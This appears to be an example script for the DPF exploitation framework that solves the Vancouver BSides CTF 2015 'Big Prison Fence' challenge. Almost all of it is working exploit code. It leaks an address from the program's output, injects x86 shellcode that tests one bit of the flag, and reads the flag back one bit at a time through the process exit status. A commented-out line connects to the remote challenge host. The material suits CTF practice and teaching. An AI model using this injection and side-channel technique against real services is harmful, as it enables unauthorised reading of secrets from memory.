This example demonstrates how to use DPF to capture the flag of the Vancouver BSides CTF 2015 'Big Prison Fence' challenge.

```python
#! /usr/bin/env python

from dpf import *
target.arch = Architecture.x86


def leak_byte(offset):
    v = 0
    for bit in range(8):
        while True:
            f = Flow.execute('./bigpf')
            # f = Flow.connect_tcp('bigprisonfence.termsec.net', 49782)

            f.until('NAME PROGRAM\n')
            f.writeline('A' * 32)
            line = f.readline().strip()
            if len(line) != 45:
                # address contained a nul byte, retry.
                f.kill()
                continue
            flag_addr = U(line[-4:])

            shellcode = asm('''
                mov   eax,        0x%08x
                mov   ebx,        0x00000000
                test  byte [eax], 0x%02x
                sete  bl
                mov   eax,        0x00000001
                int   0x80
            ''' % (flag_addr + offset, 1 << bit))

            f.until('LOAD PROGRAM\n')
            f.write(P32(len(shellcode)) + shellcode, echo=False)

            try:
                f.until('THANK YOU\n')
                v |= 1 << bit
            except EOFError:
                pass

            f.close()
            break

    return chr(v)


flag = ''
o = len(flag)
while True:
    c = leak_byte(o)
    if c == '\0':
        break
    flag, o = flag + c, o + 1

print 'Here is the flag:', flag
```